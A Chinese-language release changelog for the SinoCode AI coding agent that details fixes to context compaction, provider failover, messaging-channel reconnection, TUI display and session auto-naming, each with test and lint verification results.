复查「上下文压缩对齐 DSH 全部核心机制」声明时发现文档与测试名有一处不准确：摘要 prompt 顶层是 **6 段**（Goal / Constraints & Preferences / Progress(Done/In Progress/Blocked) / Key Decisions / Next Steps / Critical Context），而非 DSH 的 8 段（Primary Request / Key Concepts / Files & Code / Errors & Fixes / Pending Jobs / Current Work / Next Step / Critical Context）。两者语义等价（SinoCode 的 Progress 段三子段覆盖 DSH 的 Pending Jobs + Current Work + Errors & Fixes），但命名不同。

- 测试 `test_compaction_prompt_has_eight_sections_and_merge_rule` 重命名为 `test_compaction_prompt_has_fixed_structure_and_merge_rule`（实际只检查 6 段）。
- `build_compaction_prompt_for_test` doc 注释由「8 段固定结构」改为「6 段固定结构」。
- `docs/compaction-benchmark-pi-dsh.md` 三处「8 段」描述修正为「6 段（语义等价 DSH 8 段）」，结论段同步更新。
- 逐条核实 DSH 全部核心机制均有 SinoCode 对应落地（shrink validation、模型切换预压、摘要路由、独立策略表、事件审计、固定结构、O(1) 配对、stable-id 保留），并确认 SinoCode 独有「冷却闸门 + 无效熔断 + 5 级天花板 + 裁剪短路 LLM」四重兜底。

验证：`cargo test -p sinocode-core --lib` 2622 项全绿、`cargo clippy -p sinocode-core --all-targets -- -D warnings` 零告警、`rustfmt --check` 通过。

## [1.0.620] — 2026-12-02

### 修复：P3 idle-session /compact stable-id 保留（carry_over_message_ids 下沉到 compact_conversation_direct 内部）

P1.4 的 stable-id 修复此前只在 `precompact_for_model_switch` 调用点单独处理，但 `compact_conversation_direct` 的另外两个调用方——GUI 空闲态 `/compact`（`compress_context`）与 CLI `/compact`——同样经 `prompt_message_to_chat` 重建消息，会丢 `id` / `tool_calls` / `tool_call_id`，压缩后持久化、`/rewind`、导出、checkpoint 全部指向错误历史条目。

- **修复**：`carry_over_message_ids` 下沉到 `compact_conversation_direct` 内部（`context/mod.rs`），所有调用方自动继承未改动尾部消息的 stable id；`precompact_for_model_switch` 中原有单独调用已删除（避免重复）。
- **对标文档**：`docs/compaction-benchmark-pi-dsh.md` P3 标记为已落地，P1.4 段落同步更新。

验证：`cargo test -p sinocode-core --lib` 2622 项全绿、`cargo clippy -p sinocode-core --all-targets -- -D warnings` 零告警、`rustfmt --check` 通过、`check-wiring.ps1` 145 条契约 0 失败 / 0 新增零引用模块。

## [1.0.619] — 2026-12-02

### 优化：上下文压缩全链路加固（P0/P1/P2/P2.9 + 复查修复）

对标 Pi（`D:\develop\pi`）与 DSH（`deepseek-harness`）的上下文压缩实现，逐项移植其核心机制并保留本项目独有的「冷却闸门 + 无效熔断 + 5 级确定性天花板 + 裁剪短路 LLM」四重兜底。完整分析与落地状态见 `docs/compaction-benchmark-pi-dsh.md`。

- **P0 压缩死循环治理**（根因修复）：
  1. **shrink validation**（`context/mod.rs::compact_with_llm` step 7a）：摘要 token ≥ 被替换段 token 时拒绝 LLM 摘要、回退规则式压缩，结构性消除「压了反而更大」的递归膨胀死循环。
  2. **「合并而非转发」显式指令**（`build_compaction_prompt`）：增量摘要 prompt 加 `MERGE, DO NOT FORWARD VERBATIM` 规则 + 显式禁止 `<compaction count>` 嵌套，防 12 层递归膨胀。
  3. **裁剪短路 LLM**（`compact_pipeline_with_estimate`）：前 3 层裁剪已把水位压到 `POST_COMPACTION_TARGET_RATIO × threshold`（60%）以下时，跳过第 4 层 LLM 摘要，省 LLM 调用。

- **P1 多模型鲁棒性**：
  4. **模型切换预压**（`construct.rs::notify_model_switch` → `precompact_for_model_switch`）：模型切到窗口更小的目标时，先用当前 provider 做 `compact_conversation_direct`，避免直接 400；失败降级为推理阶段 `is_context_limit_error` 兜底。
  5. **摘要路由**（`context/mod.rs::resolve_summarization_target` + `agent/mod.rs::compaction_summarization_model` 配置）：摘要可路由到更小更便宜的模型，优先级「显式配置 > 最近 assistant 来源 > 当前模型」。
  6. **按 provider/model 独立策略表**（`agent/mod.rs::ModelCompactionPolicy` + `compaction_model_policies` + `resolve_model_compaction_policy`）：命中时覆盖全局 `compaction_threshold`，未命中沿用全局默认。

- **P2 工程加固**：
  7. **CompactionEvent 审计字段**（`compaction_event.rs::CompactionUsage` + `usage` / `is_llm_stream` / `summarization_model` + `usage_from_model_usage`）：摘要事件可审计，LLM 摘要时填 usage / is_llm_stream / summarization_model。
  8. **摘要 8 段固定结构 prompt**（`build_compaction_prompt`）：Goal / Constraints / Progress(Done/InProgress/Blocked) / Keys / 待办 / 已改文件 / 未改文件 / 用户偏好，结构固定防模型自由发挥。

- **P2.9 snip 切点调整改 O(1) tool-pairing 查表**（`context/mod.rs::snip_compact_if_needed`）：旧实现对每个 tool_result 从切点向前全量回溯找配对 assistant(tool_calls)，最坏 O(k²)；新实现先 O(n) 扫一遍建「tool_call_id → 最早 assistant 下标」HashMap，切点调整 O(1) 查表。长会话（200+ 条消息）切点选择从 O(n²) 降到 O(n)。

- **复查修复**（本轮新增，非 P0-P2.9 原有）：
  - **P1.4 stable-id 丢失**：`precompact_for_model_switch` 调 `compact_conversation_direct` 后经 `prompt_message_to_chat` 重建消息，会丢 `id` / `tool_calls` / `tool_call_id`，违反 P3 稳定 id 迁移约定（`/rewind`、导出、checkpoint 全部会指向错误历史条目）。修复：调用 `crate::session_store::carry_over_message_ids` 把未改动的尾部消息继承回原 id。回归测试 `test_precompact_for_model_switch_preserves_stable_ids_via_carry_over`。
  - **P1.5 用量记账错模型**：摘要路由到 `summarization_model` 后，`account_aux_usage` 仍记到 `compact_model` 账上（路由到更小模型时用量被记到主模型，成本统计失真）。修复：按实际摘要模型 `summarization_model` 记账。

回归测试（10 个新增，`context::tests`）：
- P0：`test_compact_with_llm_shrink_validation_rejects_oversized_summary`、`test_pipeline_short_circuits_llm_when_trim_reaches_target`
- P1：`test_resolve_summarization_target_precedence`、`test_resolve_model_compaction_policy_exact_match`、`test_precompact_for_model_switch_preserves_stable_ids_via_carry_over`
- P2：`test_compaction_event_audit_fields_roundtrip`、`test_compaction_event_usage_from_model_usage`、`test_compaction_prompt_has_fixed_structure_and_merge_rule`
- P2.9：`test_snip_cut_point_rolls_back_to_earliest_tool_use`、`test_snip_cut_point_orphan_tool_no_rollback`

验证：`cargo test -p sinocode-core --lib` 2622 项全绿、`cargo clippy -p sinocode-core --all-targets -- -D warnings` 零告警、`rustfmt --check` 通过、`check-wiring.ps1` 145 条契约 0 失败 / 0 新增零引用模块。

## [1.0.618] — 2026-12-01

### 修复：消息渠道「连不上」根因逐行对标 the agent harness 加固；飞书/QQ 连接状态前端可见

用户反馈各消息渠道从未实际连接测试，最担心「连接不上」。将飞书/QQ/钉钉/企微/webhook 连接层与 the agent harness（deepseek-harness）逐行对标，逐项移植其已验证的连接加固细节。完整对比见 `docs/message-channel-dsh-comparison.md`。

- **QQ 配置无法从 UI 保存（致命）**：`config.rs` 的 `set_config` 缺 `qq` 分支，前端保存 QQ 配置直接失败，QQ 渠道永远无法通过 UI 启用。补齐分支并提取 `apply_qq_config_field` 纯函数配接线测试。
- **飞书 WS 首连无重试**：建连失败即放弃，网络抖动或临时不可达时首连直接失败。对标加首连重试（带退避），连接异常退出不再静默。
- **QQ 心跳 ACK miss 不判死**：只发心跳不看 ACK，假活连接一直占位。对标加 ACK 超时计数与断连判定，提取纯函数接线，miss 达阈值即重连。
- **退避无抖动（惊群）**：QQ/企微/webhook 固定退避间隔，多实例同时重连形成惊群。统一加随机抖动并提取纯函数接线。
- **钉钉状态未回写**：钉钉连接状态未写入 `ConnectorStatus`，前端拿不到死活。补齐状态回写。
- **webhook 出站无重试**：临时失败即丢消息。加指数退避重试并提取纯函数。
- **连接状态前端不可见（接线闭环）**：新增 `feishu-conn-state` / `qq-conn-state` / `channel-status-changed` 事件后前端无监听点，状态上报「发了没人听」。飞书/QQ 设置页补 Tauri 事件监听，连接状态实时展示为「已连接/未连接」徽标，复用已有 i18n key。

验证：`rustfmt --check`（改动的 6 个 Rust 文件）、`cargo check -p sinocode-gui --all-targets`、`cargo clippy -p sinocode-gui --all-targets -- -D warnings`、`cargo test -p sinocode-gui --lib`（6 个新增接线测试通过）、GUI `npm run typecheck` / `npm run test`（58 文件 / 637 用例通过，1 skipped）、`pwsh ./scripts/check-wiring.ps1`、`cargo metadata --locked --format-version 1`。全量 workspace 验证由发布质量门执行。

## [1.0.617] — 2026-12-01

### 改进：TUI 欢迎页文案在 LOGO 动画播完后逐行显现

用户要求：欢迎页的 LOGO 动画播放完毕之后，右侧三行文案再逐行出现。

- **文案逐行显现**：`SplashAnim` 新增 `text_reveal` 计数——LOGO 动画播完的那一帧立即显示第 1 行（品牌/版本），之后每 `TEXT_LINE_MS`（180ms = 2 帧）各出一行，主标语、副标语依次跟上；动画期间文案整体隐藏。
- **行间距空一行**：右栏文案从「第 2/3/4 行连排」改为「第 1/3/5 行」，相邻两行之间各留一整行空白（垂直居中仍对准机器人的脸），避免三行挤成一坨。
- **空闲重播一致**：3 分钟空闲重播时 `text_reveal` 归零，动画重新播放后文案再逐行出现，不会出现「动画在播、文案已全显示」的错位。
- **回归测试**：`splash_reveals_taglines_line_by_line_after_logo`（纯状态机：动画中 0 行 → 播完 1 行 → 180ms 递增 → 三行封顶后 tick 不再返回重绘）与 `welcome_splash_reveals_taglines_after_logo_with_blank_lines`（真实渲染缓冲：动画中无文案 → 播完仅品牌 → 三行齐全且行号相差 2、右栏中间行全空白）。

验证：`cargo fmt --all -- --check`、`cargo clippy -p sinocode-cli --all-targets -- -D warnings`、`cargo test -p sinocode-cli --bin sinocode tui::`（400 passed）、`cargo test -p sinocode-cli --bin sinocode pixel_logo`（21 passed）。

## [1.0.616] — 2026-12-01

### 修复：会话自动命名从不生效（四处叠加缺陷）；复核最近 5 次提交

用户反馈「会话名字更新没实现」。逐段核查触发链路后确认是四处缺陷叠加，已全部修复。

- **首轮判定恒为「非首轮」（GUI，致命）**：`send_message` 的 `had_prior_history` 在**把本轮用户消息 push 进历史之后**才读取，永远为 `true`，`maybe_auto_title_session` 第一行即 `return`，命中率为零。现移到 push 之前读取。
- **首轮判定口径过宽（GUI/REPL/TUI）**：改为只计 `user`/`assistant` 真实对话正文。REPL 启动会把记忆注入成 `system` 消息，旧判定 `messages.is_empty()` 恒为 false，真正的首轮被误判成续聊，命名永远跳过。
- **自动标题形态漏认（三端）**：原判定只认「原文 take(50)」与「折叠 take(48)+…」，但轮次落盘写的是「折叠 take(50)」（无省略号），自动截取被误判成用户人工命名而跳过改名。识别逻辑上收到 core 的 `session_title_ai::title_is_auto` 单点共用，四种形态（含随机名）全认；GUI 与 CLI 的本地重复实现删除。
- **概括请求模型名带提供商前缀**：`default_model` 形如 `provider/model`，部分上游网关不认前缀会 404，概括静默失败。三端统一改走 `router.api_model_name` 归一（与 `optimize_prompt` / `health_check` / TUI 同口径）。
- **字数口径（用户同日要求调整）**：触发阈值定为**超过 30 汉字 / 60 英文**才概括；名字目标 **15~25 汉字 / 30~50 英文字符**（提示词引导，上限 25 汉字/50 英文硬截断，下限不硬卡以免丢掉达意的短名）。
- **CLI/TUI 轮次落盘**：REPL 新增 `persist_turn_to_store`、TUI 新增 `persist_turn_blocking`，每轮收尾（含失败/取消）都把会话落盘，与 GUI 轮次收尾保存同语义；此前只在 `/save` 与退出时写盘，进程中途崩溃会整轮丢失。AI 概括排在落盘之后调用，消除「会话文件不存在而跳过命名」的缺口。空对话不写、`--no-save` 跳过、读失败不覆盖原数据三道护栏保留。

复核最近 5 次提交（`601dcada`..`f122dd64`）：router 冷却/claim 分层选路、子代理工具别名归一、TUI 状态栏优先级、`ChatPanel` 的 `agentRef` 镜像与 effect 依赖收敛均未发现阻断性回归；本次顺带删除重构后遗留的无调用 `title_is_auto` 副本（`clippy -D warnings` 已拦下）。

验证：`cargo check`（core/cli/gui）、`cargo clippy -p sinocode-core -p sinocode-cli -p sinocode-gui --all-targets -- -D warnings`、`cargo test -p sinocode-core --lib session_title_ai`（13 passed）、`cargo test -p sinocode-models --lib`（434 passed）、`cargo test -p sinocode-cli --bin sinocode tui::`（399 passed）、`cargo test -p sinocode-cli --bin sinocode repl`（27 passed）、GUI `npm run typecheck` / `npm run test`（635 passed）、`pwsh ./scripts/check-wiring.ps1`（145/145）。

## [1.0.615] — 2026-12-01

### 修复：TUI 状态栏「新版本安装提醒」的显示优先级过低

- **问题**：状态栏把「↑ 新版本 vX 可用 · 重启升级」/「✓ vX 已装 · 重启可应用」的 `BarCell` 优先级设为 `2`（全栏最低）。窄屏（约 100 列起）会先丢这条提醒，再丢品牌与 `/hotkeys 键位` 入口，用户看不到有新版可装。
- **修复**：提醒优先级提升为 `14`，高于键位入口 `13`、权限 `12`、模式 `10`、模型 `9`、项目 `8`、品牌 `6`，仅低于最右状态段 `99`（等待审批/推理中必须始终可见）。丢弃顺序变为：先品牌、再项目/模型/模式/权限，最后才丢键位入口与安装提醒。
- **回归测试**：`status_bar_update_notice_outranks_brand_and_key_hints` 用真实渲染缓冲锁定——100 列时品牌让位而提醒保留；44 列时 `/hotkeys` 让位而提醒保留；「已装」与「可用」两态共用同一优先级。

验证：`rustfmt --check`、`cargo clippy -p sinocode-cli --all-targets -- -D warnings`、`cargo test -p sinocode-cli --bin sinocode tui::`（398 passed）。

## [1.0.614] — 2026-12-01

### 修复：模型在多个提供商之间反复切换（冷却被误判成模型不存在）；TUI 命令行输入态与 `/resume` 根目录

证据：会话 `C:\Users\CY\.sinocode\sessions\session_202611302132447890000.jsonl`、用量账本 `C:\Users\CY\.sinocode\usage\2026-11-30.jsonl`、应用日志 `C:\Users\CY\AppData\Roaming\sinocode\logs\app_2026-W49.log`。完整时间线与根因见 `docs/model-failover-2026-11-30.md`。

- **模型反复切换根治**：提供商连续失败后进入**提供商级**冷却，`find_provider_for_model` 在冷却期把该提供商整体剔除，于是它的任何模型都被判成「不在任何已注册提供商的可用模型列表中」，`route()` 遂回退自动链；冷却到期又切回，再超时再冷却。用户换同家模型时判定的是同一句错误，所以「切了也不行」。现新增 `find_provider_for_model_with_policy(model, allow_cooling_provider)`：**用户显式选择**豁免冷却并钉住提供商（失败如实报错、不静默改派），**自动恢复**写入的 override 不继承该特权（`user_override_is_explicit`），避免「恢复候选正好是刚冷却的提供商」→ 再失败 → 再恢复的死循环。
- **自动选路不再降级**：所有认领该模型的提供商都在冷却期时直接报「处于冷却期（剩余 N 秒）」，交由顺序链换下一个候选，不再出现「`route()` 报 A、请求实际落到 B」。
- **两次选路统一**：`route()` 与 `chat_with_model` / `chat_stream_for_model` 共用 `claim_tier`（显式登记 → 动态目录 → 来者不拒）+ 名称排序，消除 `providers` HashMap 随机顺序造成的跨轮/跨进程漂移与 prompt cache 冷启动。
- **模型名污染**：冷却降级剥离 `provider/model` 前缀（`magpie/auto/hy4flash` 不再整串发 API）；`sanitize_available_models` 去重、`normalize_provider_default_model` 归一，避免配置加载期重写 `config.toml`。
- **不再误报切换**：删除 `step_infer.rs` 请求前那次 `notify_route_fallback`，只保留响应后的真实回退提示。
- **非推理路径一致**：`/model`、`/config set` 同步 router override（`tui/commands.rs:896`），修掉 `/think` 推理强度提示、`/doctor`、`/resume` 后重建的子代理、会话自动命名仍按启动模型解析提供商的问题；`/resume` 切换与保存 override 时用 `restore_user_override(model, explicit)` 保留显式语义。
- **子代理工具别名**：`resolve_tool_name` 增加 `exec|execute` 别名，修掉日志中「工具 'exec' 不在子代理的允许列表中」。
- **TUI 命令行输入态**：输入 `!` / `!!` 进入命令行时，输入框切换边框、提示符与占位文案，明确当前在输入 CLI 命令而不是对话消息。
- **GUI TODO 条动画**：展开由「从右向左」改为**自上而下**（`origin-top`），鼠标移出 100ms 后**自下向上**收起，方向与展开相反。
- **TUI `/resume` 根目录**：选择 Session 后调用 `switch_project_root`，工作根目录同步切换为该 Session 所在目录。

验证：`cargo fmt --all -- --check`、`cargo check --workspace --all-targets`、`cargo clippy -p sinocode-models -p sinocode-core -p sinocode-tools -p sinocode-cli --all-targets -- -D warnings`、`cargo test -p sinocode-models --lib`（434 passed）、`cargo test -p sinocode-cli --bin sinocode tui::`（397 passed）、GUI `npm run typecheck` / `npm run test`（635 passed）、`pwsh ./scripts/check-wiring.ps1`（145/145）、`cargo metadata --locked` 均通过。

## [1.0.613] — 2026-11-30

### 修复：会话 15:54 段暴露的重复空转、todo 参数失败与总结失真；新增会话自动标题

证据：`session_202611300938284540000.jsonl` L263–L324（用户反馈"没完成"后的 30 秒内 5 次重叠读 render.rs、9 次 todo_write、1 次参数校验失败，最后仍出现引用不存在代码的总结）。完整分析见 `docs/session-analysis-2026-11-30.md`。

- **`todo_write` 参数失败根治**：`normalize_todo_write_args` 见到 `todos` 键就早退，字符串化数组被 coerce 包成 `["[{...}]"]` 并报 `/todos/0 is not of type "object"`。现先解析字符串再归一（最多三层；裸文本仍交 schema 报错，分层契约不变），保留 merge。
- **重复读取提示**：`read_file` 结果里的 `[FILE_READ_META: read_range=...]` 解析行区间；同路径重叠 ≥50%、期间无成功写操作时计数，第 3 次起注入"别再重复读"提示，写操作推进世代重置。补上 `find_readonly_churn` 阈值 6 与合法分块读之间的空档。
- **todo 回执权威性**：core 在回执补 `[当前任务进度 1/3]` 全量快照，并识别逐字重复提交的清单；根治"模型看不出进度、连写 8 次"的事故。
- **Goal Gate 总结 sanity**：拦中文任务配纯英文总结；校验总结里 `文件:行号` 引用是否真实存在且未越界（超大文件跳过，不放宽也不阻断）；仅当同一句用"可能是…"支撑完成结论时才拦未验证猜测，避免误伤方案讨论。
- **验证门禁增强**（上一版已发）：验证类命令非 0 退出码拦截收尾；失败回执附真实 stdout/stderr；常见 cargo 命令形态错误给正确写法；编辑失败已有「最接近位置」时不再整文件回读。
- **既有 flaky 修复**：`test_format_code_uses_subproject_for_tsx` 改为先写出目标文件，避免本机 npm 缓存里有 prettier 时因格式化不存在文件而失败。
- **新特性**：会话自动标题（CLI/TUI/GUI 接线）、动态窗口标题、模型选择配置与相关回归测试。

验证：`cargo fmt --all -- --check`、`cargo clippy --workspace --all-targets -- -D warnings`、`cargo test --workspace --lib --bins -j 2`、`cargo test -p sinocode-core --lib`（2609 passed）、GUI `npm run typecheck` / `npm run test`（635 passed）、`pwsh ./scripts/check-wiring.ps1`（145/145）、`cargo metadata --locked` 均通过。

## [1.0.612] — 2026-11-30

### 修复：验证失败仍宣称完成、工具失败丢失证据、write_file 参数教学失效

证据：`C:\Users\CY\.sinocode\sessions\session_202611300938284540000.jsonl`（09:38 起，113 轮推理 / 117 次工具调用；末态 `Completed`，但目标测试 `status_bar_drops_decor_before_context_on_medium_width` 仍 FAILED）。完整分类与证据见 `docs/session-analysis-2026-11-30.md`。

- **Goal Gate 验证门禁**：`AgentLoop` 新增 `last_verification_failed`，从 `ToolExecutionResult.details.exit_code` 读取真实退出码（`run_command` 非 0 退出仍返回 success=true，旧门禁读不到）。只对 `cargo test/check/clippy/build`、`npm test`、`pytest` 等构建/测试/lint 命令记账，`rg` 无匹配返回 1 不误判；强/弱两条完成分支在验证失败且未重跑通过时拦截总结，保留「拦截后无新工作」闩锁防复读。
- **失败回执附上真实证据**：`apply_inline_verify` 把 verify 输出尾部写进 error；`shape_tool_result_content` 失败时附回工具原始 stdout/stderr（截断 4000 字），不再只剩「建议: 未知错误」导致盲试；「内联验证失败」归为 `Persistent` 并给出可操作恢复提示。
- **命令形态定向提示**：`cargo test --lib`（包只有 bin）、`cargo clean --tests`、`--test <用例名>` 三类高频误用直接给出正确命令形态，省去反复猜错参数。
- **编辑失败回读降噪**：`edit_file` 已有「最接近位置 + 差异行」诊断时不再整文件自动回读，避免关键差异被无关头部淹没。
- **状态栏任务收口**：测试断言改为保留真实 ASCII 空格（`/hotkeys 键位`），移除上一会话误加的 `mode_text` 前导空格；15 个状态栏测试全绿。
- **既有失败修复**：`normalize_write_file_args` 收窄——空文件推断只适用于纯路径调用；夹带 `intent` 等未知字段时交回 schema 的 `required: [content]` 报错与 v1.0.511「正确形态」教学，`test_write_file_missing_content_error_teaches_correct_shape` 恢复通过。

验证：`cargo fmt --all -- --check`、`cargo clippy -p sinocode-tools/-p sinocode-core/-p sinocode-cli --all-targets -- -D warnings`、`cargo test -p sinocode-cli --bin sinocode`（615 passed）、`cargo test -p sinocode-core --lib`（2600 passed）、`cargo test -p sinocode-tools`（全绿）、`mcp_conformance`、`check-wiring.ps1`（139/139）均通过。

## [1.0.611] — 2026-11-30

### 复核最近 6 次提交与 TUI 压缩归档修复

- 复核最近 6 次提交：Rust 与 GUI 修复未发现阻断性回归；合并 `1.0.610` 重复发布段。
- `FileTree` 的 `list_files` 返回值在初始加载、根目录刷新、子目录展开三处统一走数组守卫，避免契约变化或 mock 返回对象/null 时渲染崩溃。
- 修复 TUI 上下文压缩后把压缩摘要/续行提醒回灌成用户输入的问题：`MessagesSynced` 只回灌真实对话，插话协议包装还原为用户原话。
- 修复 TUI 上滚看不到压缩前聊天记录的问题：core 在压缩事件中透传被移除的完整 user/assistant 消息，TUI 直接归档，不再依赖尾部逐字比对；4 层管线 snip 折叠也发归档事件。

验证：`cargo fmt --all -- --check`、`cargo clippy -p sinocode-cli --bins --tests -- -D warnings`、`cargo clippy -p sinocode-core --lib -- -D warnings`、`cargo test -p sinocode-cli --bin sinocode tui::`、`cargo test -p sinocode-core --lib context::tests::test_compact_pipeline_reports_removed_display_messages`、`pwsh ./scripts/check-wiring.ps1`、`cargo metadata --locked --format-version 1`、`cd gui && npm run typecheck && npm run test` 均通过。

## [1.0.610] — 2026-11-30

### 修复：21 点后工作会话的重复总结、工具参数失败与目标状态丢失

证据：`C:\Users\CY\.sinocode\sessions\session_202611292108397500000.jsonl`（21:08–21:42，154 条 assistant 消息、167 次工具调用）。分析结论见 `docs/session-runtime-issues-2026-11-29.md`；同批全面 bug 审计见 `docs/bug-audit-2026-11-29.md`。

- **重复总结 / todo 批量回退**：Goal Gate 的 `verify` 证据匹配要求历史命令完整包含整条复合命令，而执行器按 shell 分段执行，`cargo fmt ... && echo OK` 这类 verify 永远失配，已完成的 todo 被退回 `in_progress`，模型反复重写清单并重复总结。`review.rs` 改为先收集同 tool_call_id 的失败结果，再按 `&&`/`;`/`|`/换行拆出核心片段做精确匹配；失败不会被后续成功副本洗白，纯 `echo`/`cd` 不算验证证据。
- **工具参数失败根治**：核心层参数闸门与工具执行器共用 `normalize_tool_args`。`write_file` 只给路径时按创建空文件归一（裸 `{}` 仍由核心闸门拦截，防止流中丢参被误判成空文件）；`create_goal`/`update_goal` 支持 `success_criteria → criteria`、stringified array 拆包、描述别名，并用第一条用户自述成功条件兜底描述。`write_file` schema 显式声明路径字段别名和 `anyOf`，不再出现“描述说必填、required 却标可选”的自相矛盾。
- **错误归因与回执**：区分 `tool_arguments_truncated`（JSON 真被截断）与 `tool_arguments_invalid`（JSON 完整但字段写错/漏填）。后者不再弹“流式传输被截断”黄色诊断，首轮失败回执直接列出正确字段名和参数形态，避免模型继续猜别名、原样重发。
- **目标状态跨轮恢复**：GUI 每轮重建 `AgentLoop` 后，目标工具入口按历史成功的 `create_goal` 恢复 `GoalCondition`；`/goal clear` 之后的旧目标不再复活，宿主显式设置的目标不被覆盖。
- **长命令转后台提示**：延迟工具首轮提示补充禁令——后台命令启动后不要重复发起同类命令，应读取日志或 `read_tool_result` 等待完成，减少 cargo 多进程互抢 `target/.cargo-build-lock` 与手动 `taskkill` 的噪声。
- **全面 bug 审计修复（13 项）**：GUI mock 启动期返回值形状、版本号兜底、窗口监听重复注册、reasoning 气泡吞没、`useAgent`/`FileTree` 类型守卫、iframe 沙箱；核心层审批放行集与规则去重/空串过滤、UTF-8 标识符字节边界、MCP 路径 `..` 误杀、工具注册表并发注册竞态。误判和设计取舍记入审计文档，未硬修。

验证：`cargo fmt --all -- --check`、`cargo check --workspace --all-targets`、`cargo clippy --workspace --all-targets -- -D warnings`、`cargo test -p sinocode-core --lib`（2593 passed）、`cargo test -p sinocode-tools --lib`（790 passed / 1 ignored）、`mcp_conformance`、`check-wiring.ps1`（139/139）、`cargo metadata --locked`、GUI `npm run typecheck` / `npm run test`（621 passed）/ `npm run test:e2e`（7 passed）均通过。

### 复核 21 点后会话：修复批次参数哨兵、路径别名 schema 与目标状态恢复

发布前再次复核 `session_202611292108397500000` 的修复后确认三处残余风险：

- `step_decide` 的整批失败化入口此前只认 `TRUNCATED_FINISH_REASONS`，
  `collect_stream` 新设的 `tool_arguments_invalid` 哨兵未进入该分支；同批里一条
  坏参数调用和一条好参数调用会分开处理，好参数仍可能执行。现在批次入口显式
  放行 `is_tool_arguments_invalid()`，但保持该哨兵不属于「截断」集合，避免污染
  流式截断语义。
- `write_file` 的 schema 曾把 `file_path` 硬塞进通用 `required`，而执行器同时
  接受 `path` / `file_path` / `file`；这会让模型用合法别名时被前置闸门拒绝。
  现在用 `anyOf` 表达「三个路径别名任一必填」，通用 `required` 仅保留
  `content`；核心层 `missing_business_required_params` 同步消费 `anyOf`，
  `format_param_spec` 将别名标为「任一必填」，反馈与真实 schema 一致。
- `restore_goal_condition_from_history` 以前只看 assistant 的 `create_goal`
  tool_call，不核对配对 tool_result 是否成功。现在先收集「已创建目标」成功的
  call_id，只从这些调用恢复 Custom 目标；失败的 create 不再被复活。

另补回一条 UI 回归文案：底部栏 Agent 模式芯片已直接显示模式名（不再带
「模式:」前缀），e2e 断言同步更新；独立复跑与全量 e2e 均通过。

**验证**：`cargo fmt --all -- --check`、`cargo check --workspace --all-targets`、
`cargo clippy --workspace --all-targets -- -D warnings`、
`cargo test -p sinocode-tools --lib`（791 passed / 1 ignored）、
`cargo test -p sinocode-core --lib`（2596 passed）、
`cargo test -p sinocode-tools --test mcp_conformance`、
`pwsh ./scripts/check-wiring.ps1`（139/139）、
`cargo metadata --locked --format-version 1`、
`cd gui && npm run typecheck && npm run test`（621 passed / 1 skipped）、
`cd gui && npm run test:e2e`（7 passed）全部通过。

## [1.0.609] — 2026-11-29

### 调整：低产出空转的首轮收敛提示提前到 16 轮

15:50 会话实证：历史配置 `max_low_output_iterations=64` 时，首轮收敛提示要等硬停阈值的一半（32 轮）才出现，前 10 轮对不存在词的重复搜索完全没干预。`low_output_nudge_checkpoint` 的 stage-0 改为 `min(max/2, 16)`：默认 `max=16` 仍是第 8 轮，历史 `max=64` 提前到第 16 轮；stage-1 与硬停阈值不变。新增断言覆盖 `max=64 → 16`、`max=32 → 16`。

### 复核 15:50 会话：TUI 底部栏与 Ctrl+P 修复

逐条复核 `session_202611291518474370000`（15:50–16:10）后发现问题清单：

1. **「就续」被误读成「键位」**（需求 3 未满足）：原文「模式保持不变，'就续'移动最右侧」中的「就续」是「就绪」的口语/笔误，对应 `render.rs` 的 `AppStatus::Idle => "就绪"` 状态段。原改动把 `/hotkeys键位` 移到最右、状态段仍留在左段第 4 格。修复：状态段抽成 `status_cell()` 放进右段末尾、优先级 99；`/hotkeys 键位` 回到其左侧、优先级由误写的 99 改为 13。新增回归断言状态段在最右且 40 列窄屏仍可见。
2. **Ctrl+P 修复无效**：原改动在编辑态拦截 `Char('p')+CONTROL` 并给 keymap 加 `ctrl('P')`，但用户看到的 `[112;5u` 是 kitty CSI-u 的字节被拆成 7 个**无 CONTROL 修饰**的普通字符（112='p'，5=CTRL）——这两个改动都匹配不到该事件形状，等于没修。真因：本机 Windows 上应用自己写入 `\x1b[>1u` 开启 DISAMBIGUATE，而 crossterm 0.28.1 的 Windows 事件源走 Win32 `InputRecord`、**没有 CSI-u 解码器**。修复：撤回两处无效改动，`push/pop_keyboard_enhancement()` 以 `keyboard_enhancement_enabled()`（`!cfg!(windows)`）门控，Windows 不再开启无法解析的协议；新增平台门控回归测试。
3. **窄屏优先级倒置**：原改动给 `/hotkeys` 优先级 99，导致 20 列时状态/权限被丢、只剩键位入口。修复见第 1 条（状态 99 > 键位 13 > 权限 12）。
4. **80 列下新增提示被剥光**：两阶段丢弃先剥全部 hint 再丢整格，80 列时品牌版本/Ctrl+P/权限切换三段提示全被剥掉，且对应测试被弱化。160 列断言仍覆盖三段提示；保留 80 列只校验主值的降级口径。
5. **过时注释与死路径**：`render.rs` 多处仍写「分支」「最右端是键位入口」，优先级注释写 13 而代码是 99；`git_branch` 渲染层已不消费但仍在启动时探测。已统一注释并恢复 `/hotkeys 键位` 原有空格文案。
6. **空绑定产生空 hint**（第二轮复核发现）：用户摘掉 `TogglePlan` 绑定后 `plan_key_hint` 为空，仍会给模式格挂一个零宽度 hint，白占一次降级循环、也违背「无绑定不写假提示」契约。修复：空串时不挂 hint。
7. **压缩摘要把记忆注入块当根任务**（第二轮复核发现，15:58 会话实证）：`context/mod.rs` 采集折叠段最早/最近用户消息时直接用 `msg.content.as_text()`，未剥离 `<retrieved_context>…</retrieved_context>`。结果折叠摘要把一条 39 天前的 provider 配置记忆标成「根任务（最早用户指令）」，模型随后围绕错误根任务自证。修复：采集前统一走 `strip_retrieved_context_blocks()`；新增回归测试断言注入块不进摘要、真实指令保留。

过程问题（非代码缺陷）：反复搜字面量「就续」7 次无果（应先用 UI 文案「就绪」推断）、多次声明「立即修改」却继续读文件（两次触发 Goal Gate 收尾仲裁）、两次对 bin-only crate 用 `--lib` 跑测试、凭猜测拼不存在的路径、分多次修编辑引入的类型/clippy 错误、16:05 处出现自相矛盾的按键解码推理却仍坚持错误修复方案。

验证：`cargo fmt --check`、`cargo check --workspace --all-targets`、`cargo clippy --workspace --all-targets -D warnings`、`cargo test -p sinocode-core --lib`（2587 通过）、`cargo test -p sinocode-cli --bin sinocode`（615 通过 / 1 忽略）、`mcp_conformance`、`check-wiring.ps1`（139 契约 0 失败）、`cargo metadata --locked` 全通过；新增/更新的状态段、键盘协议门控、压缩摘要剥离记忆注入块测试均通过。注：`cargo test --workspace --lib --bins` 在本机遇到系统页面文件不足（`os error 1455`），分 crate 跑全绿，非代码回归。

